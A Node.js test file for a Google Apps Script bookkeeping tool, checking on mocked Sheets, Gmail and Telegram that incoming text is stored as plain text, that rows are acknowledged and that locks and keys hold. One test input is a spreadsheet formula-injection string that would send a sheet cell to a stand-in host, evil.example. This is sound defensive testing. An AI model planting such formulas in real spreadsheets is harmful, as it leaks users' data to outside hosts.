/* gas-munimji.test.js: munim/gas/Munimji.gs run on a small model of Sheets, Gmail and Telegram.
   node test/gas-munimji.test.js        GS=<another Munimji.gs> to try an older one
   The model: a string that begins like a formula becomes one (its text is gone), unless the cell is plain text or the string
   has an apostrophe in front; clear() takes the formats too, clearContents() does not. Whether Sheets keeps the apostrophe of a
   plain-text cell as a part of the text is not certain, so everything runs both ways. */
const fs = require('fs');
const path = require('path');
const vm = require('vm');
const SRC = fs.readFileSync(process.env.GS || path.join(__dirname, '..', 'munim', 'gas', 'Munimji.gs'), 'utf8');
let n = 0,
  bad = 0;
function ok(what, c, more) {
  n++;
  if (!c) {
    bad++;
    console.log('FAIL ' + what + (more === undefined ? '' : ': ' + JSON.stringify(more)));
  }
}
const KEY = 'k'.repeat(32),
  TG = 's'.repeat(32);

function world(keep) {
  const W = { formulas: [], locks: 0, held: false, log: [], sent: [], tg: [], hours: [], labels: { 'CONVEX-BANK': [], 'CONVEX-TENDER': [] }, breakAt: '', now: new Date('2026-12-23T03:30:00Z') };
  class Sh {
    constructor(name) {
      this.name = name;
      this.v = [];
      this.plain = new Set();
    }
    getMaxRows() {
      return 1000;
    }
    getLastRow() {
      let r = this.v.length;
      while (r && !(this.v[r - 1] || []).some((x) => x !== undefined && x !== '')) r--;
      return r;
    }
    clear() {
      this.v = [];
      this.plain = new Set();
      return this;
    }
    clearContents() {
      this.v = [];
      return this;
    }
    getRange(r, c, nr = 1, nc = 1) {
      const s = this;
      const put = (i, j, x) => {
        const cell = r + i + ':' + (c + j),
          row = (s.v[r - 1 + i] = s.v[r - 1 + i] || []);
        if (W.breakAt === s.name) throw new Error('Sheets is not there');
        if (typeof x === 'string' && x[0] === "'") x = s.plain.has(cell) && keep ? x : x.slice(1);
        else if (typeof x === 'string' && !s.plain.has(cell)) {
          if (/^[=+]/.test(x)) {
            W.formulas.push([s.name, x]);
            x = '#ERROR!';
          } else if (/^\d{4}-\d\d-\d\d$/.test(x)) x = new (vm.runInContext('Date', ctx))(x + 'T00:00:00Z');
        }
        row[c - 1 + j] = x;
      };
      return {
        setNumberFormat(f) {
          for (let i = 0; i < nr; i++) for (let j = 0; j < nc; j++) s.plain[f === '@' ? 'add' : 'delete'](r + i + ':' + (c + j));
          return this;
        },
        setValues(a) {
          if (a.length !== nr || a[0].length !== nc) throw new Error('size');
          a.forEach((row, i) => row.forEach((x, j) => put(i, j, x)));
        },
        setValue(x) {
          put(0, 0, x);
        },
        getValues: () => Array.from({ length: nr }, (_, i) => Array.from({ length: nc }, (_, j) => ((s.v[r - 1 + i] || [])[c - 1 + j]) ?? '')),
      };
    }
  }
  const sheets = (W.sheets = {});
  const ss = { getId: () => 'ID', getUrl: () => 'u', getSheetByName: (x) => sheets[x] || null, insertSheet: (x) => (sheets[x] = new Sh(x)) };
  const props = (W.props = { KEY, TG_SECRET: TG, TG_CHATS: '111, 222', TG_TOKEN: 'T' });
  let uid = 0;
  const trigger = (f) => {
    const t = { timeBased: () => t, everyDays: () => t, everyHours: () => t, inTimeZone: () => t, atHour: (h) => (W.hours.push([f, h]), t), create: () => t };
    return t;
  };
  const ctx = {
    console,
    Logger: { log: (x) => W.log.push(x) },
    PropertiesService: { getScriptProperties: () => ({ getProperty: (k) => props[k] ?? null, setProperty: (k, v) => (props[k] = v) }) },
    SpreadsheetApp: { openById: () => ss, create: () => ss },
    Utilities: { formatDate: (d) => new Date(d).toISOString().slice(0, 10), getUuid: () => 'u' + ++uid },
    LockService: {
      getScriptLock: () => ({
        waitLock() {
          if (W.held) throw new Error('lock');
          W.held = true;
          W.locks++;
        },
        releaseLock() {
          W.held = false;
        },
      }),
    },
    ContentService: { createTextOutput: (t) => ({ t, setMimeType() { return this; } }), MimeType: {} },
    UrlFetchApp: { fetch: (u, o) => (W.tg.push(JSON.parse(o.payload)), { getResponseCode: () => 200 }) },
    MailApp: { getRemainingDailyQuota: () => 100, sendEmail: (to, s, t) => (W.lockedAtSend = W.held, W.sent.push([s, t])) },
    Session: { getEffectiveUser: () => ({ getEmail: () => 'me@example.com' }) },
    ScriptApp: { getProjectTriggers: () => [], newTrigger: trigger },
    GmailApp: {
      getUserLabelByName: (x) => {
        if (W.breakAt === x) throw new Error('Gmail is not there');
        return { x };
      },
      createLabel: (x) => ({ x }),
      search: (q) => W.labels[/label:(\S+)/.exec(q)[1]],
    },
  };
  vm.createContext(ctx);
  vm.runInContext(SRC, ctx);
  W.ctx = ctx;
  W.clock = (iso) => vm.runInContext('CLOCK_ = ' + JSON.stringify(iso), ctx);
  W.clock('2026-12-23T04:00:00Z');
  W.raw = (b, p = {}) => ctx.doPost({ parameter: p, postData: { contents: typeof b === 'string' ? b : JSON.stringify(b) } }).t;
  W.post = (b) => JSON.parse(W.raw(Object.assign({ key: W.props.KEY }, b)));
  W.say = (id, text, chat = 111) => W.raw({ update_id: id, message: { chat: { id: chat }, text, from: { first_name: 'me' } } }, { tg: TG });
  W.box = () => W.post({ op: 'inbox' }).items || [];
  W.mail = (id, subj, body = 'body', from = 'stranger@example.com') => {
    const at = new Date(W.now.getTime() + 1000 * ++uid); // each a second after the one before
    const th = { done: 0, addLabel: () => th.done++, getMessages: () => [{ getDate: () => at, getId: () => id, getFrom: () => from, getSubject: () => subj, getPlainBody: () => body }] };
    return th;
  };
  ctx.store_();
  return W;
}

for (const keep of [false, true]) {
  const say = (t) => t + (keep ? ' (apostrophe kept)' : '');
  /* ---- A6-1: outside text stays text ---- */
  let W = world(keep);
  const evil = '=IMAGE("https://evil.example/?x="&plan!D1) tender';
  W.labels['CONVEX-TENDER'] = [W.mail('a', 'tender one')];
  W.ctx.munimMail();
  W.labels['CONVEX-BANK'] = [W.mail('b', evil, '+91 debited', '@bank')];
  W.labels['CONVEX-TENDER'] = [W.mail('c', evil, 'x')];
  W.ctx.munimMail();
  W.say(1, '=2000+500 diesel');
  W.say(2, '-500 diesel');
  W.say(3, "'quoted'");
  let B = W.box();
  ok(say('nothing from outside became a formula'), !W.formulas.length, W.formulas);
  ok(say('the subject of a mail is read back as it was'), B.some((x) => x.kind === 'bank' && x.sub === evil && x.text === '+91 debited' && x.from === '@bank'), B);
  ok(say('a tender mail too'), B.some((x) => x.kind === 'tender' && x.text === evil + '\nx'), B);
  ok(say('a Telegram line too'), B.some((x) => x.text === '=2000+500 diesel') && B.some((x) => x.text === '-500 diesel') && B.some((x) => x.text === "'quoted'"), B);
  const item = { id: '=id', d: '2026-12-24', from: '2026-12-23', text: '=HYPERLINK("x")', lv: 1 };
  W.post({ op: 'plan', items: [item] });
  W.post({ op: 'plan', items: [item] });
  ok(say('the plan too, also when it is written again'), !W.formulas.length && W.ctx.readPlan_(W.ctx.store_())[0].text === item.text && W.ctx.readPlan_(W.ctx.store_())[0].d === item.d, W.formulas);
  ok(say('no cell holds a bare formula sign'), Object.values(W.sheets).every((s) => s.v.every((r) => r.every((x) => typeof x !== 'string' || !/^[=+@]/.test(x) || !keep))));

  /* ---- A6-2: rows stay until they are acknowledged ---- */
  W = world(keep);
  for (let i = 0; i < 5; i++) W.say(100 + i, 'line ' + i);
  B = W.box();
  ok(say('five came'), B.length === 5, B.length);
  ok(say('asked again (the answer was lost): the same five, the same ids'), JSON.stringify(W.box()) === JSON.stringify(B));
  let r = W.post({ op: 'ack', ids: B.slice(0, 3).map((x) => x.id) });
  ok(say('ack takes away just those'), r.ok && r.n === 3 && r.left === 2 && W.box().map((x) => x.text).join() === 'line 3,line 4', r);
  r = W.post({ op: 'ack', ids: B.slice(0, 3).map((x) => x.id) });
  ok(say('the same ack twice does nothing'), r.ok && r.n === 0 && W.box().length === 2, r);
  ok(say('ack without ids does nothing'), W.post({ op: 'ack' }).ok && W.box().length === 2);
  ok(say('ack without the KEY does nothing'), JSON.parse(W.raw({ key: 'x', op: 'ack', ids: B.map((x) => x.id) })).ok === false && W.box().length === 2);
  W.say(200, 'a new one');
  ok(say('what came in meanwhile is there'), W.box().map((x) => x.text).join() === 'line 3,line 4,a new one');
}

/* ---- A6-7: Telegram's numbers ---- */
let W = world(false);
W.say(900000000, 'first');
W.say(900000000, 'first');
W.say(5, 'after a quiet week, a lower number');
W.say(5, 'after a quiet week, a lower number');
W.say(900000001, 'next');
ok('exact repeats are dropped, a lower number is not', W.box().map((x) => x.text).join('|') === 'first|after a quiet week, a lower number|next', W.box());
for (let i = 0; i < 260; i++) W.say(1000 + i, 'x' + i);
ok('at most 200 numbers are remembered', JSON.parse(W.ctx.getState_(W.ctx.store_()).tgSeen || '[]').length === 200);
ok('and at most 200 messages are held', W.box().length === 200);
W = world(false);
W.say(1, 'hello', 333);
ok('a stranger adds nothing', W.box().length === 0);
W.say(2, '/start', 333);
W.say(2, '/start', 333);
ok('/start is answered once', W.tg.length === 1 && /333/.test(W.tg[0].text), W.tg);
W.breakAt = 'inbox';
try {
  W.say(7, 'kept');
} catch (e) {}
W.breakAt = '';
W.say(7, 'kept');
ok('a line that could not be stored is taken when Telegram sends it again', W.box().length === 1, W.box());

/* ---- A6-8: switched off ---- */
W = world(false);
W.post({ op: 'plan', items: [{ id: 'a', d: '2026-12-24', from: '2026-12-23', text: 'party: 55 lakh', lv: 1 }] });
ok('on: the message goes', W.ctx.munimMorning() === 'sent' && /55 lakh/.test(W.sent[0][1]));
W.post({ op: 'plan', items: [], off: 1 });
for (const d of ['2026-12-24', '2026-12-26', '2027-01-05']) {
  W.clock(d + 'T02:00:00Z');
  ok('off: nothing goes on ' + d, W.ctx.munimMorning() === 'nothing' && W.sent.length === 1, W.sent);
}
W.post({ op: 'plan', items: [] });
W.clock('2027-01-20T02:00:00Z');
ok('on, but the app is not opened: he is told, as before', W.ctx.munimMorning() === 'sent' && W.sent.length === 2);

/* ---- A6-10: the KEY, the lock, the order, the hour ---- */
W = world(false);
W.props.KEY = 'k'.repeat(23);
ok('a KEY of 23 characters is refused', W.post({ op: 'ping' }).ok === false);
W.props.KEY = 'k'.repeat(24);
ok('one of 24 works', W.post({ op: 'ping' }).ok === true);
W.props.KEY = '';
ok('no KEY: refused', W.post({ op: 'ping' }).ok === false);
W.props.KEY = KEY;
let l0 = W.locks;
W.raw({ key: 'x'.repeat(32), op: 'ping' });
W.raw('not json');
W.raw({ update_id: 1 }, { tg: 'wrong' });
ok('a stranger never gets the lock', W.locks === l0, W.locks - l0);
ok('and learns nothing', W.raw({ key: 'x', op: 'ping' }) === '{"ok":false}' && W.raw({}, { tg: 'x' }) === 'ok');
W.held = true;
ok('the lock taken: the right KEY is told no', W.post({ op: 'ping' }).ok === false);
W.held = false;
W.post({ op: 'ping' });
ok('the lock is given back', !W.held);

W = world(false);
const a = (W.labels['CONVEX-BANK'][0] = W.mail('m1', 'bank')),
  b = (W.labels['CONVEX-TENDER'][0] = W.mail('m2', 'tender'));
W.breakAt = 'CONVEX-TENDER';
try {
  W.ctx.munimMail();
} catch (e) {}
W.breakAt = '';
ok('the second label failed: the mail of the first is stored', W.box().length === 1 && a.done === 1, W.box());
W.ctx.munimMail();
ok('the next hour brings the other, and none twice', W.box().map((x) => x.kind).join() === 'bank,tender' && b.done === 1, W.box());
W.ctx.munimMail();
ok('and nothing after that', W.box().length === 2);
W = world(false);
const c = (W.labels['CONVEX-BANK'][0] = W.mail('m3', 'bank'));
W.breakAt = 'inbox';
try {
  W.ctx.munimMail();
} catch (e) {}
W.breakAt = '';
ok('not stored: not marked as taken', c.done === 0);
W.ctx.munimMail();
ok('so it comes the next hour', W.box().length === 1 && c.done === 1);
W.breakAt = 'state';
W.labels['CONVEX-BANK'] = [W.mail('m4', 'bank 2')];
try {
  W.ctx.munimMail();
} catch (e) {}
W.breakAt = '';
W.ctx.munimMail();
ok('stored but not marked: it is not stored twice', W.box().length === 2, W.box());

W = world(false);
W.post({ op: 'plan', items: [{ id: 'a', d: '2026-12-23', from: '2026-12-23', text: 'x', lv: 1 }] });
l0 = W.locks;
W.ctx.munimMorning();
ok('the morning message holds the lock while it reads', W.locks === l0 + 1 && W.lockedAtSend === true && !W.held);
for (const [v, h] of [['0', 0], ['', 7], ['6', 6], ['23', 23], ['40', 23], ['abc', 7]]) {
  W.props.MORNING_HOUR = v;
  W.hours.length = 0;
  W.ctx.setup();
  ok('MORNING_HOUR=' + JSON.stringify(v) + ' is ' + h, W.hours[0][1] === h, W.hours);
}
W.props.KEY = 'short';
W.log.length = 0;
W.ctx.setup();
ok('setup says that the KEY is too short', W.log.some((x) => /KEY ટૂંકી/.test(x)));

if (bad) {
  console.log(bad + ' of ' + n + ' checks failed');
  process.exit(1);
}
console.log(n + ' checks passed');
